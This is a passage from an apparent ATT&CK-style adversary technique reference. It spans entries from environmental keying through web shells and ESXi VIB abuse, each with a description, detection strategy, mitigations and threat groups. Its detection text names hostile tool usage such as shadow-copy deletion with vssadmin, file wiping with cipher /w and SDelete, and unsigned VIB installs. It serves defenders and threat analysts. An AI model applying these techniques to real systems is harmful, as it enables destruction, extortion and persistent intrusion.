Used by: APT-C-36, APT38, BlackByte, Contagious Interview, Gamaredon Group

### T1480.001 Environmental Keying
Tactics: stealth. Platforms: Linux, Windows, macOS.
Adversaries may environmentally key payloads or other features of malware to evade defenses and constraint execution to a specific target environment. Environmental keying uses cryptography to constrain execution or actions based on adversary supplied environment specific conditions that are expected to be present on the target. Environmental keying is an implementation of Execution Guardrails that utilizes cryptographic techniques for deriving encryption/decryption keys from specific types of values in a given computing environment. Values can be derived from target-specific elements and used to generate a decryption key for an encrypted payload. Target-specific values can be derived from s
Detection: Environmental Keying Discovery-to-Decryption Behavioral Chain Detection Strategy - Windows-specific environmental keying behavioral chain: (1) Rapid system information discovery through multiple techniques (WMI queries, registry enumeration, network share discovery, hostname/domain checks), (2) Target validation through s
Mitigations: Do Not Mitigate
Used by: APT41, Equation

### T1480.002 Mutual Exclusion
Tactics: stealth. Platforms: Linux, macOS, Windows.
Adversaries may constrain execution or actions based on the presence of a mutex associated with malware. A mutex is a locking mechanism used to synchronize access to a resource. Only one thread or process can acquire a mutex at a given time. While local mutexes only exist within a given process, allowing multiple threads to synchronize access to a resource, system mutexes can be used to synchronize the activities of multiple processes. By creating a unique system mutex associated with a particular malware, adversaries can verify whether or not a system has already been compromised. In Linux environments, malware may instead attempt to acquire a lock on a mutex file. If the malware is able to
Detection: Detection of Mutex-Based Execution Guardrails Across Platforms - Adversary-created named mutex using system APIs (e.g., CreateMutexW) followed by conditional process termination or alternate code path indicating malware avoiding reinfection.
Mitigations: Do Not Mitigate
Used by: APT38, Kimsuky

### T1482 Domain Trust Discovery
Tactics: discovery. Platforms: Windows.
Adversaries may attempt to gather information on domain trust relationships that may be used to identify lateral movement opportunities in Windows multi-domain/forest environments. Domain trusts provide a mechanism for a domain to allow access to resources based on the authentication procedures of another domain. Domain trusts allow the users of the trusted domain to access resources in the trusting domain. The information discovered may help the adversary conduct SID-History Injection, Pass the Ticket, and Kerberoasting. Domain trusts can be enumerated using the `DSEnumerateDomainTrusts()` Win32 API call, .NET methods, and LDAP. The Windows utility Nltest is known to be used by adversaries 
Detection: Detection of Domain Trust Discovery via API, Script, and CLI Enumeration - Adversary uses nltest, PowerShell, or Win32/.NET API to enumerate domain trust relationships (via DSEnumerateDomainTrusts, GetAllTrustRelationships, or LDAP queries), followed by discovery or authentication staging.
Mitigations: Audit; Network Segmentation
Used by: Akira, BlackByte, Chimera, Earth Lusca, FIN8, Lotus Blossom

### T1484 Domain or Tenant Policy Modification
Tactics: defense-impairment, privilege-escalation. Platforms: Windows, Identity Provider.
Adversaries may modify the configuration settings of a domain or identity tenant to evade defenses and/or escalate privileges in centrally managed environments. Such services provide a centralized means of managing identity resources such as devices and accounts, and often include configuration settings that may apply between domains or tenants such as trust relationships, identity syncing, or identity federation. Modifications to domain or tenant settings may include altering domain Group Policy Objects (GPOs) in Microsoft Active Directory (AD) or changing trust settings for domains, including federation trust relationships between domains or tenants. With sufficient permissions, adversarie
Detection: Detection of Domain or Tenant Policy Modifications via AD and Identity Provider - Adversary modifies Group Policy Objects (GPOs), domain trust, or directory service objects via GUI, CLI, or programmatic APIs. Behavior includes creation/modification of GPOs, delegation permissions, trust objects, or rogue domain controlle
Mitigations: Audit; Privileged Account Management; User Account Management

### T1484.001 Group Policy Modification
Tactics: defense-impairment, privilege-escalation. Platforms: Windows.
Adversaries may modify Group Policy Objects (GPOs) to subvert the intended discretionary access controls for a domain, usually with the intention of escalating privileges on the domain. Group policy allows for centralized management of user and computer settings in Active Directory (AD). GPOs are containers for group policy settings made up of files stored within a predictable network path `\<DOMAIN>\SYSVOL\<DOMAIN>\Policies\`. Like other objects in AD, GPOs have access controls associated with them. By default all user accounts in the domain have permission to read GPOs. It is possible to delegate GPO access control permissions, e.g. write access, to specific users or groups in the domain. 
Detection: Detection of Group Policy Modifications via AD Object Changes and File Activity - Adversary modifies GPO containers or files under SYSVOL using LDAP, ADSI, PowerShell (e.g., New-GPOImmediateTask) or GUI tools. This includes directory object changes (e.g., gPCFileSysPath), delegation assignments (SeEnableDelegationPrivile
Mitigations: Audit; User Account Management
Used by: APT41, Cinnamon Tempest, Indrik Spider, Storm-0501, VOID MANTICORE

### T1484.002 Trust Modification
Tactics: defense-impairment, privilege-escalation. Platforms: Identity Provider, Windows.
Adversaries may add new domain trusts, modify the properties of existing domain trusts, or otherwise change the configuration of trust relationships between domains and tenants to evade defenses and/or elevate privileges.Trust details, such as whether or not user identities are federated, allow authentication and authorization properties to apply between domains or tenants for the purpose of accessing shared resources. These trust objects may include accounts, credentials, and other authentication material applied to servers, tokens, and domains. Manipulating these trusts may allow an adversary to escalate privileges and/or evade defenses by modifying settings to add objects which they contr
Detection: Detection of Trust Relationship Modifications in Domain or Tenant Policies - Adversary modifies Active Directory domain trust settings via `netdom`, `nltest`, or PowerShell to add new domain trust or alter federation. Modifications occur in AD object attributes like trustDirection, trustType, trustAttributes, often 
Mitigations: Privileged Account Management; User Account Management
Used by: Scattered Spider, Storm-0501

### T1485 Data Destruction
Tactics: impact. Platforms: Containers, ESXi, IaaS, Linux, macOS, Windows.
Adversaries may destroy data and files on specific systems or in large numbers on a network to interrupt availability to systems, services, and network resources. Data destruction is likely to render stored data irrecoverable by forensic techniques through overwriting files or data on local and remote drives. Common operating system file deletion commands such as `del` and `rm` often only remove pointers to files without wiping the contents of the files themselves, making the files recoverable by proper forensic methodology. This behavior is distinct from Disk Content Wipe and Disk Structure Wipe because individual files are destroyed rather than sections of a storage disk or the disk's logi
Detection: Detection of Data Destruction Across Platforms via Mass Overwrite and Deletion Patterns - Adversary spawns command-line tools (e.g., del, cipher /w, SDelete) or scripts to recursively delete or overwrite user/system files. This may be correlated with abnormal file IO activity, registry writes, or tampering in critical system dir
Mitigations: Multi-factor Authentication; Data Backup; User Account Management
Used by: APT38, LAPSUS$, Lazarus Group, Sandworm Team, ShinyHunters, Storm-0501

### T1485.001 Lifecycle-Triggered Deletion
Tactics: impact. Platforms: IaaS.
Adversaries may modify the lifecycle policies of a cloud storage bucket to destroy all objects stored within. Cloud storage buckets often allow users to set lifecycle policies to automate the migration, archival, or deletion of objects after a set period of time. If a threat actor has sufficient permissions to modify these policies, they may be able to delete all objects at once. For example, in AWS environments, an adversary with the `PutLifecycleConfiguration` permission may use the `PutBucketLifecycle` API call to apply a lifecycle policy to an S3 bucket that deletes all objects in the bucket after one day. In addition to destroying data for purposes of extortion and Financial Theft, adve
Detection: Detection of Lifecycle Policy Modifications for Triggered Deletion in IaaS Cloud Storage - Adversary with write access to storage modifies lifecycle policies (e.g., via PutBucketLifecycle) to schedule rapid object deletion across one or more storage buckets. This is often used to trigger impact (destruction), remove logs (defense
Mitigations: User Account Management; Data Backup

### T1486 Data Encrypted for Impact
Tactics: impact. Platforms: ESXi, IaaS, Linux, macOS, Windows.
Adversaries may encrypt data on target systems or on large numbers of systems in a network to interrupt availability to system and network resources. They can attempt to render stored data inaccessible by encrypting files or data on local and remote drives and withholding access to a decryption key. This may be done in order to extract monetary compensation from a victim in exchange for decryption or a decryption key (ransomware) or to render data permanently inaccessible in cases where the key is not saved or transmitted. In the case of ransomware, it is typical that common user files like Office documents, PDFs, images, videos, audio, text, and source code files will be encrypted (and ofte
Detection: Detection of Multi-Platform File Encryption for Impact - High-frequency file write operations using uncommon extensions, followed by ransom note creation, registry tampering, or shadow copy deletion. Often uses CLI tools like vssadmin, wbadmin, cipher, or PowerShell.
Mitigations: Behavior Prevention on Endpoint; Data Backup
Used by: APT38, APT41, Akira, BlackByte, FIN7, FIN8

### T1489 Service Stop
Tactics: impact. Platforms: ESXi, IaaS, Linux, macOS, Windows.
Adversaries may stop or disable services on a system to render those services unavailable to legitimate users. Stopping critical services or processes can inhibit or stop response to an incident or aid in the adversary's overall objectives to cause damage to the environment. Adversaries may accomplish this by disabling individual services of high importance to an organization, such as `MSExchangeIS`, which will make Exchange content inaccessible. In some cases, adversaries may stop or disable many or all services to render systems unusable. Services or processes may not allow for modification of their data stores while running. Adversaries may stop services or processes in order to conduct D
Detection: Behavioral Detection for Service Stop across Platforms - Adversary disables or stops critical services (e.g., Exchange, SQL, AV, endpoint monitoring) using native utilities or API calls, often preceding destructive actions (T1485, T1486). Behavioral chain: Elevated execution context + stop-servic
Mitigations: Network Segmentation; User Account Management; Out-of-Band Communications Channel; Restrict Registry Permissions; Restrict File and Directory Permissions
Used by: Indrik Spider, Kimsuky, LAPSUS$, Lazarus Group, Medusa Group, Sandworm Team

### T1490 Inhibit System Recovery
Tactics: impact. Platforms: Containers, ESXi, IaaS, Linux, macOS, Network Devices, Windows.
Adversaries may delete or remove built-in data and turn off services designed to aid in the recovery of a corrupted system to prevent recovery. This may deny access to available backups and recovery options. Operating systems may contain features that can help fix corrupted systems, such as a backup catalog, volume shadow copies, and automatic repair features. Adversaries may disable or delete system recovery features to augment the effects of Data Destruction and Data Encrypted for Impact. Furthermore, adversaries may disable recovery notifications, then corrupt backups. A number of native Windows utilities have been used by adversaries to disable or delete system recovery features: * `vssa
Detection: Behavioral Detection for T1490 - Inhibit System Recovery - Process chains that use native utilities (vssadmin, wbadmin, diskshadow, bcdedit, REAgentC, wmic) with arguments to delete shadow copies, disable recovery, or remove backup catalogs
Mitigations: Execution Prevention; Operating System Configuration; User Account Management; Data Backup
Used by: BlackByte, Medusa Group, Sandworm Team, Scattered Spider, Storm-0501, VOID MANTICORE

### T1491 Defacement
Tactics: impact. Platforms: Windows, IaaS, Linux, macOS, ESXi.
Adversaries may modify visual content available internally or externally to an enterprise network, thus affecting the integrity of the original content. Reasons for Defacement include delivering messaging, intimidation, or claiming (possibly false) credit for an intrusion. Disturbing or offensive images may be used as a part of Defacement in order to cause user discomfort, or to pressure compliance with accompanying messages.
Detection: Defacement via File and Web Content Modification Across Platforms - Adversary modifies website or application-hosted content via unauthorized file changes or script injections, often by exploiting web servers or CMS access.
Mitigations: Data Backup

### T1491.001 Internal Defacement
Tactics: impact. Platforms: ESXi, Linux, macOS, Windows.
An adversary may deface systems internal to an organization in an attempt to intimidate or mislead users, thus discrediting the integrity of the systems. This may take the form of modifications to internal websites or server login messages, or directly to user systems with the replacement of the desktop wallpaper. Disturbing or offensive images may be used as a part of Internal Defacement in order to cause user discomfort, or to pressure compliance with accompanying messages. Since internally defacing systems exposes an adversary's presence, it often takes place after other intrusion goals have been accomplished.
Detection: Internal Website and System Content Defacement via UI or Messaging Modifications - Adversary modifies internal UI messages (e.g., login banners, desktop wallpapers) or hosted intranet web pages by creating or altering content files using scripts or unauthorized access. Often preceded by privilege escalation or web shell d
Mitigations: Data Backup
Used by: BlackByte, Gamaredon Group, Lazarus Group, ShinyHunters

### T1491.002 External Defacement
Tactics: impact. Platforms: Windows, IaaS, Linux, macOS.
An adversary may deface systems external to an organization in an attempt to deliver messaging, intimidate, or otherwise mislead an organization or users. External Defacement may ultimately cause users to distrust the systems and to question/discredit the system’s integrity. Externally-facing websites are a common victim of defacement; often targeted by adversary and hacktivist groups in order to push a political message or spread propaganda. External Defacement may be used as a catalyst to trigger events, or as a response to actions taken by an organization or government. Similarly, website defacement may also be used as setup, or a precursor, for future attacks such as Drive-by Compromise.
Detection: Behavioral Detection of External Website Defacement across Platforms - Adversary modifies externally-facing web content by accessing and overwriting hosted HTML/JS/CSS files, typically following web shell deployment, credential abuse, or exploitation of web application vulnerabilities.
Mitigations: Data Backup
Used by: Ember Bear, Sandworm Team

### T1495 Firmware Corruption
Tactics: impact. Platforms: Linux, macOS, Network Devices, Windows.
Adversaries may overwrite or corrupt the flash memory contents of system BIOS or other firmware in devices attached to a system in order to render them inoperable or unable to boot, thus denying the availability to use the devices and/or the system. Firmware is software that is loaded and executed from non-volatile memory on hardware devices in order to initialize and manage device functionality. These devices may include the motherboard, hard drive, or video cards. In general, adversaries may manipulate, overwrite, or corrupt firmware in order to deny the use of the system or devices. For example, corruption of firmware responsible for loading the operating system for network devices may re
Detection: Firmware Modification via Flash Tool or Corrupted Firmware Upload - Firmware flash utility invoked with elevated privileges followed by raw access to firmware device path or changes to boot configuration.
Mitigations: Update Software; Privileged Account Management; Boot Integrity

### T1496 Resource Hijacking
Tactics: impact. Platforms: Windows, IaaS, Linux, macOS, Containers, SaaS.
Adversaries may leverage the resources of co-opted systems to complete resource-intensive tasks, which may impact system and/or hosted service availability. Resource hijacking may take a number of different forms. For example, adversaries may: * Leverage compute resources in order to mine cryptocurrency * Sell network bandwidth to proxy networks * Generate SMS traffic for profit * Abuse cloud-based messaging services to send large quantities of spam messages In some cases, adversaries may leverage multiple types of Resource Hijacking at once.
Detection: Resource Hijacking Detection Strategy - Persistent high CPU utilization combined with suspicious command-line execution (e.g., mining tools or obfuscated scripts) and outbound connections to mining/proxy networks.

### T1496.001 Compute Hijacking
Tactics: impact. Platforms: Windows, IaaS, Linux, macOS, Containers.
Adversaries may leverage the compute resources of co-opted systems to complete resource-intensive tasks, which may impact system and/or hosted service availability. One common purpose for Compute Hijacking is to validate transactions of cryptocurrency networks and earn virtual currency. Adversaries may consume enough system resources to negatively impact and/or cause affected machines to become unresponsive. Servers and cloud-based systems are common targets because of the high potential for available resources, but user endpoint systems may also be compromised and used for Compute Hijacking and cryptocurrency mining. Containerized environments may also be targeted due to the ease of deploym
Detection: Multi-Platform Behavioral Detection for Compute Hijacking - Sustained execution of resource-intensive processes (e.g., cryptocurrency miners), often launched via scheduled tasks, WMI, or PowerShell. These processes frequently establish persistent external connections and attempt to evade detection u
Used by: APT41, Blue Mockingbird, Rocke, TeamTNT

### T1496.002 Bandwidth Hijacking
Tactics: impact. Platforms: Linux, Windows, macOS, IaaS, Containers.
Adversaries may leverage the network bandwidth resources of co-opted systems to complete resource-intensive tasks, which may impact system and/or hosted service availability. Adversaries may also use malware that leverages a system's network bandwidth as part of a botnet in order to facilitate Network Denial of Service campaigns and/or to seed malicious torrents. Alternatively, they may engage in proxyjacking by selling use of the victims' network bandwidth and IP address to proxyware services. Finally, they may engage in internet-wide scanning in order to identify additional targets for compromise. In addition to incurring potential financial costs or availability disruptions, this techniqu
Detection: Detect Excessive or Unauthorized Bandwidth Usage for Botnet, Proxyjacking, or Scanning Purposes - Processes invoking network-intensive child processes or uploading large data volumes, often from non-standard user or system contexts, with evidence of long-duration TCP/UDP sessions to unusual destinations.

### T1496.003 SMS Pumping
Tactics: impact. Platforms: SaaS.
Adversaries may leverage messaging services for SMS pumping, which may impact system and/or hosted service availability. SMS pumping is a type of telecommunications fraud whereby a threat actor first obtains a set of phone numbers from a telecommunications provider, then leverages a victim’s messaging infrastructure to send large amounts of SMS messages to numbers in that set. By generating SMS traffic to their phone number set, a threat actor may earn payments from the telecommunications provider. Threat actors often use publicly available web forms, such as one-time password (OTP) or account verification fields, in order to generate SMS traffic. These fields may leverage services such as T
Detection: Detection Strategy for Resource Hijacking: SMS Pumping via SaaS Application Logs - Automated and repetitive triggering of SMS messages through OTP/account verification fields on SaaS platforms, leveraging background messaging APIs such as Twilio, AWS SNS, or Amazon Cognito to generate traffic toward attacker-controlled nu
Mitigations: Application Developer Guidance

### T1496.004 Cloud Service Hijacking
Tactics: impact. Platforms: SaaS.
Adversaries may leverage compromised software-as-a-service (SaaS) applications to complete resource-intensive tasks, which may impact hosted service availability. For example, adversaries may leverage email and messaging services, such as AWS Simple Email Service (SES), AWS Simple Notification Service (SNS), SendGrid, and Twilio, in order to send large quantities of spam / Phishing emails and SMS messages. Alternatively, they may engage in LLMJacking by leveraging reverse proxies to hijack the power of cloud-hosted AI models. In some cases, adversaries may leverage services that the victim is already using. In others, particularly when the service is part of a larger cloud platform, they may
Detection: Detection Strategy for Cloud Service Hijacking via SaaS Abuse - Adversary gains access to cloud-hosted services such as AWS SES, SNS, or OpenAI API, enables or modifies usage policies, and initiates resource-intensive actions (e.g., mass email/SMS or LLM queries), often from unauthorized regions or unde

### T1497 Virtualization/Sandbox Evasion
Tactics: stealth, discovery. Platforms: Linux, macOS, Windows.
Adversaries may employ various means to detect and avoid virtualization and analysis environments. This may include changing behaviors based on the results of checks for the presence of artifacts indicative of a virtual machine environment (VME) or sandbox. If the adversary detects a VME, they may alter their malware to disengage from the victim or conceal the core functions of the implant. They may also search for VME artifacts before dropping secondary or additional payloads. Adversaries may use the information learned from Virtualization/Sandbox Evasion during automated discovery to shape follow-on behaviors. Adversaries may use several methods to accomplish Virtualization/Sandbox Evasion
Detection: Detection Strategy for T1497 Virtualization/Sandbox Evasion - Execution of discovery commands or API calls for virtualization artifacts (e.g., registry keys, device drivers, services), sleep/skipped execution behavior, or sandbox evasion DLLs before payload deployment.
Used by: Contagious Interview, Darkhotel, Saint Bear

### T1497.001 System Checks
Tactics: stealth, discovery. Platforms: Linux, macOS, Windows.
Adversaries may employ various system checks to detect and avoid virtualization and analysis environments. This may include changing behaviors based on the results of checks for the presence of artifacts indicative of a virtual machine environment (VME) or sandbox. If the adversary detects a VME, they may alter their malware to disengage from the victim or conceal the core functions of the implant. They may also search for VME artifacts before dropping secondary or additional payloads. Adversaries may use the information learned from Virtualization/Sandbox Evasion during automated discovery to shape follow-on behaviors. Specific checks will vary based on the target and/or adversary, but may 
Detection: Virtualization/Sandbox Evasion via System Checks across Windows, Linux, macOS - Script or binary performs a rapid sequence of system discovery checks (e.g., CPU count, RAM size, registry keys, running processes) indicative of VM detection
Used by: Darkhotel, Evilnum, Gamaredon Group, Kimsuky, OilRig, Volt Typhoon

### T1497.002 User Activity Based Checks
Tactics: stealth, discovery. Platforms: Linux, macOS, Windows.
Adversaries may employ various user activity checks to detect and avoid virtualization and analysis environments. This may include changing behaviors based on the results of checks for the presence of artifacts indicative of a virtual machine environment (VME) or sandbox. If the adversary detects a VME, they may alter their malware to disengage from the victim or conceal the core functions of the implant. They may also search for VME artifacts before dropping secondary or additional payloads. Adversaries may use the information learned from Virtualization/Sandbox Evasion during automated discovery to shape follow-on behaviors. Adversaries may search for user activity on the host based on var
Detection: Detect User Activity Based Sandbox Evasion via Input & Artifact Probing - Process execution that probes user activity artifacts (e.g., desktop files, registry history) following recent user login/unlock events.
Used by: Darkhotel, FIN7

### T1497.003 Time Based Checks
Tactics: stealth, discovery. Platforms: Linux, macOS, Windows.
Adversaries may employ various time-based methods to detect virtualization and analysis environments, particularly those that attempt to manipulate time mechanisms to simulate longer elapses of time. This may include enumerating time-based properties, such as uptime or the system clock. Adversaries may use calls like `GetTickCount` and `GetSystemTimeAsFileTime` to discover if they are operating within a virtual machine or sandbox, or may be able to identify a sandbox accelerating time by sampling and calculating the expected value for an environment's timestamp before and after execution of a sleep function.
Detection: Detect Time-Based Evasion via Sleep, Timer Loops, and Delayed Execution - Process creation involving suspicious delays (e.g., Sleep, ping -n loops, WaitForSingleObject), followed by sensitive system access or lateral movement behaviors.

### T1498 Network Denial of Service
Tactics: impact. Platforms: Windows, IaaS, Linux, macOS, Containers.
Adversaries may perform Network Denial of Service (DoS) attacks to degrade or block the availability of targeted resources to users. Network DoS can be performed by exhausting the network bandwidth services rely on. Example resources include specific websites, email services, DNS, and web-based applications. Adversaries have been observed conducting network DoS attacks for political purposes and to support other malicious activities, including distraction, hacktivism, and extortion. A Network DoS will occur when the bandwidth capacity of the network connection to a system is exhausted due to the volume of malicious traffic directed at the resource or the network connections and network devic
Detection: Behavioral Detection of T1498 – Network Denial of Service Across Platforms - Executable or script generating large outbound network traffic targeting remote hosts or known amplification ports
Mitigations: Filter Network Traffic
Used by: APT28

### T1498.001 Direct Network Flood
Tactics: impact. Platforms: Windows, IaaS, Linux, macOS.
Adversaries may attempt to cause a denial of service (DoS) by directly sending a high-volume of network traffic to a target. This DoS attack may also reduce the availability and functionality of the targeted system(s) and network. Direct Network Floods are when one or more systems are used to send a high-volume of network packets towards the targeted service's network. Almost any network protocol may be used for flooding. Stateless protocols such as UDP or ICMP are commonly used but stateful protocols such as TCP can be used as well. Botnets are commonly used to conduct network flooding attacks against networks and services. Large botnets can generate a significant amount of traffic from sys
Detection: Direct Network Flood Detection across IaaS, Linux, Windows, and macOS - High-volume packet generation by local processes (e.g., PowerShell, cmd, curl.exe) or network service processes resulting in excessive outbound traffic over short time window, correlated with abnormal resource usage or degraded host respons
Mitigations: Filter Network Traffic

### T1498.002 Reflection Amplification
Tactics: impact. Platforms: Windows, IaaS, Linux, macOS.
Adversaries may attempt to cause a denial of service (DoS) by reflecting a high-volume of network traffic to a target. This type of Network DoS takes advantage of a third-party server intermediary that hosts and will respond to a given spoofed source IP address. This third-party server is commonly termed a reflector. An adversary accomplishes a reflection attack by sending packets to reflectors with the spoofed address of the victim. Similar to Direct Network Floods, more than one system may be used to conduct the attack, or a botnet may be used. Likewise, one or more reflectors may be used to focus traffic on the target. This Network DoS attack may also reduce the availability and functiona
Detection: Detection Strategy for Reflection Amplification DoS (T1498.002) - Outbound spoofed traffic to known amplification protocols (e.g., DNS, NTP, Memcached) combined with abnormal network traffic volume targeting remote reflectors, resulting in disproportionate traffic returned to a victim
Mitigations: Filter Network Traffic

### T1499 Endpoint Denial of Service
Tactics: impact. Platforms: Windows, Linux, macOS, Containers, IaaS.
Adversaries may perform Endpoint Denial of Service (DoS) attacks to degrade or block the availability of services to users. Endpoint DoS can be performed by exhausting the system resources those services are hosted on or exploiting the system to cause a persistent crash condition. Example services include websites, email services, DNS, and web-based applications. Adversaries have been observed conducting DoS attacks for political purposes and to support other malicious activities, including distraction, hacktivism, and extortion. An Endpoint DoS denies the availability of a service without saturating the network used to provide access to the service. Adversaries can target various layers of 
Detection: Endpoint Resource Saturation and Crash Pattern Detection Across Platforms - Excessive resource exhaustion or service crash induced by processes launched by users or scripts that rapidly consume CPU/memory or attempt malformed service interactions.
Mitigations: Filter Network Traffic
Used by: Sandworm Team

### T1499.001 OS Exhaustion Flood
Tactics: impact. Platforms: Linux, macOS, Windows.
Adversaries may launch a denial of service (DoS) attack targeting an endpoint's operating system (OS). A system's OS is responsible for managing the finite resources as well as preventing the entire system from being overwhelmed by excessive demands on its capacity. These attacks do not need to exhaust the actual resources on a system; the attacks may simply exhaust the limits and available resources that an OS self-imposes. Different ways to achieve this exist, including TCP state-exhaustion attacks such as SYN floods and ACK floods. With SYN floods, excessive amounts of SYN packets are sent, but the 3-way TCP handshake is never completed. Because each OS has a maximum number of concurrent 
Detection: Endpoint DoS via OS Exhaustion Flood Detection Strategy - Burst of incomplete TCP handshakes (e.g., SYN floods) or uncorrelated ACK packets targeting the state table resulting in OS resource exhaustion.
Mitigations: Filter Network Traffic

### T1499.002 Service Exhaustion Flood
Tactics: impact. Platforms: Windows, IaaS, Linux, macOS.
Adversaries may target the different network services provided by systems to conduct a denial of service (DoS). Adversaries often target the availability of DNS and web services; however, others have been targeted as well. Web server software can be attacked through a variety of means, some of which apply generally while others are specific to the software being used to provide the service. One example of this type of attack is known as a simple HTTP flood, where an adversary sends a large number of HTTP requests to a web server to overwhelm it and/or an application that runs on top of it. This flood relies on raw volume to accomplish the objective, exhausting any of the various resources re
Detection: Detection Strategy for Endpoint DoS via Service Exhaustion Flood - High-frequency, repetitive service requests (e.g., HTTP, TLS renegotiation) originating from a single or small set of source IPs targeting endpoint web services or application ports, leading to exhaustion of CPU or memory on targeted Window
Mitigations: Filter Network Traffic

### T1499.003 Application Exhaustion Flood
Tactics: impact. Platforms: Windows, IaaS, Linux, macOS.
Adversaries may target resource intensive features of applications to cause a denial of service (DoS), denying availability to those applications. For example, specific features in web applications may be highly resource intensive. Repeated requests to those features may be able to exhaust system resources and deny access to the application or the server itself.
Detection: Application Exhaustion Flood Detection Across Platforms - Repeated invocation of high-resource application endpoints or GUI components causing CPU and memory spikes, logged as elevated request volumes, prolonged handle locks, or frequent crash recoveries.
Mitigations: Filter Network Traffic

### T1499.004 Application or System Exploitation
Tactics: impact. Platforms: Windows, IaaS, Linux, macOS.
Adversaries may exploit software vulnerabilities that can cause an application or system to crash and deny availability to users. Some systems may automatically restart critical applications and services when crashes occur, but they can likely be re-exploited to cause a persistent denial of service (DoS) condition. Adversaries may exploit known or zero-day vulnerabilities to crash applications and/or systems, which may also lead to dependent applications and/or systems to be in a DoS condition. Crashed or restarted applications or systems may also have other effects such as Data Destruction, Firmware Corruption, Service Stop etc. which may further cause a DoS condition and deny availability 
Detection: Detection Strategy for Endpoint DoS via Application or System Exploitation - Exploitation of system or application vulnerability (e.g., CVE-based exploit) followed by service crash, restart, or repeated failure within a short time frame, impacting application/system availability.
Mitigations: Filter Network Traffic

### T1505 Server Software Component
Tactics: persistence. Platforms: Windows, Linux, macOS, Network Devices, ESXi.
Adversaries may abuse legitimate extensible development features of servers to establish persistent access to systems. Enterprise server applications may include features that allow developers to write and install software or scripts to extend the functionality of the main application. Adversaries may install malicious components to extend and abuse server applications.
Detection: Detection Strategy for T1505 - Server Software Component - Installation of malicious IIS/Apache/SQL server modules that later execute command-line interpreters or establish outbound connections.
Mitigations: Code Signing; Audit; Restrict Registry Permissions; Disable or Remove Feature or Program; Boot Integrity

### T1505.001 SQL Stored Procedures
Tactics: persistence. Platforms: Windows, Linux.
Adversaries may abuse SQL stored procedures to establish persistent access to systems. SQL Stored Procedures are code that can be saved and reused so that database users do not waste time rewriting frequently used SQL queries. Stored procedures can be invoked via SQL statements to the database using the procedure name or via defined events (e.g. when a SQL server application is started/restarted). Adversaries may craft malicious stored procedures that can provide a persistence mechanism in SQL database servers. To execute operating system commands through SQL syntax the adversary may have to enable additional functionality, such as xp_cmdshell for MSSQL Server. Microsoft SQL Server can enabl
Detection: Detection Strategy for SQL Stored Procedures Abuse via T1505.001 - Creation or modification of stored procedures invoking xp_cmdshell or CLR assemblies for command execution and persistence.
Mitigations: Audit; Code Signing; Privileged Account Management

### T1505.002 Transport Agent
Tactics: persistence. Platforms: Linux, Windows.
Adversaries may abuse Microsoft transport agents to establish persistent access to systems. Microsoft Exchange transport agents can operate on email messages passing through the transport pipeline to perform various tasks such as filtering spam, filtering malicious attachments, journaling, or adding a corporate signature to the end of all outgoing emails. Transport agents can be written by application developers and then compiled to .NET assemblies that are subsequently registered with the Exchange server. Transport agents will be invoked during a specified stage of email processing and carry out developer defined tasks. Adversaries may register a malicious transport agent to provide a persi
Detection: Detection Strategy for T1505.002 - Transport Agent Abuse (Windows/Linux) - Adversary registers a malicious Microsoft Exchange transport agent DLL (.NET assembly), configures it via PowerShell or Exchange Management Shell, and persists code execution by manipulating email processing logic based on rules or headers.
Mitigations: Privileged Account Management; Audit; Code Signing

### T1505.003 Web Shell
Tactics: persistence. Platforms: Linux, macOS, Network Devices, Windows.
Adversaries may backdoor web servers with web shells to establish persistent access to systems. A Web shell is a Web script that is placed on an openly accessible Web server to allow an adversary to access the Web server as a gateway into a network. A Web shell may provide a set of functions to execute or a command-line interface on the system that hosts the Web server. In addition to a server-side script, a Web shell may have a client interface program that is used to talk to the Web server (e.g. China Chopper Web shell client).
Detection: Web Shell Detection via Server Behavior and File Execution Chains - Unexpected file creation in web directories followed by web server processes (e.g., w3wp.exe) spawning command shells or script interpreters (e.g., cmd.exe, powershell.exe)
Mitigations: Disable or Remove Feature or Program; User Account Management
Used by: APT28, APT29, APT32, APT38, APT39, APT5

### T1505.004 IIS Components
Tactics: persistence. Platforms: Windows.
Adversaries may install malicious components that run on Internet Information Services (IIS) web servers to establish persistence. IIS provides several mechanisms to extend the functionality of the web servers. For example, Internet Server Application Programming Interface (ISAPI) extensions and filters can be installed to examine and/or modify incoming and outgoing IIS web requests. Extensions and filters are deployed as DLL files that export three functions: `Get{Extension/Filter}Version`, `Http{Extension/Filter}Proc`, and (optionally) `Terminate{Extension/Filter}`. IIS modules may also be installed to extend IIS web servers. Adversaries may install malicious ISAPI extensions and filters t
Detection: Detection Strategy for T1505.004 - Malicious IIS Components - Adversary installs or modifies IIS components (ISAPI filters, extensions, or modules) using DLL files registered via configuration changes or administrative tools like AppCmd.exe. These components intercept or manipulate HTTP requests/respo
Mitigations: Privileged Account Management; Execution Prevention; Audit; Code Signing

### T1505.005 Terminal Services DLL
Tactics: persistence. Platforms: Windows.
Adversaries may abuse components of Terminal Services to enable persistent access to systems. Microsoft Terminal Services, renamed to Remote Desktop Services in some Windows Server OSs as of 2022, enable remote terminal connections to hosts. Terminal Services allows servers to transmit a full, interactive, graphical user interface to clients via RDP. Windows Services that are run as a "generic" process (ex: `svchost.exe`) load the service's DLL file, the location of which is stored in a Registry entry named `ServiceDll`. The `termsrv.dll` file, typically stored in `%SystemRoot%\System32\`, is the default `ServiceDll` value for Terminal Services in `HKLM\System\CurrentControlSet\services\Term
Detection: Detection Strategy for T1505.005 – Terminal Services DLL Modification (Windows) - Adversary modifies or replaces the Terminal Services DLL (`termsrv.dll`) or changes the associated `ServiceDll` Registry value to load an arbitrary or patched DLL that enables persistent and enhanced RDP access. This may include binary repl
Mitigations: Audit; Restrict Registry Permissions

### T1505.006 vSphere Installation Bundles
Tactics: persistence. Platforms: ESXi.
Adversaries may abuse vSphere Installation Bundles (VIBs) to establish persistent access to ESXi hypervisors. VIBs are collections of files used for software distribution and virtual system management in VMware environments. Since ESXi uses an in-memory filesystem where changes made to most files are stored in RAM rather than in persistent storage, these modifications are lost after a reboot. However, VIBs can be used to create startup tasks, apply custom firewall rules, or deploy binaries that persist across reboots. Typically, administrators use VIBs for updates and system maintenance. VIBs can be broken down into three components: * VIB payload: a `.vgz` archive containing the directories
Detection: Detect Abuse of vSphere Installation Bundles (VIBs) for Persistent Access - Malicious VIB installation for persistence via `esxcli software vib install` using `--force` or `--no-sig-check`, enabling custom startup scripts or firewall rules. Behavior chain: (1) unsigned/suspicious VIB installation → (2) startup scri
Mitigations: Boot Integrity; Code Signing; Audit
Used by: UNC3886

### T1518 Software Discovery
Tactics: discovery. Platforms: ESXi, IaaS, Linux, macOS, Windows.
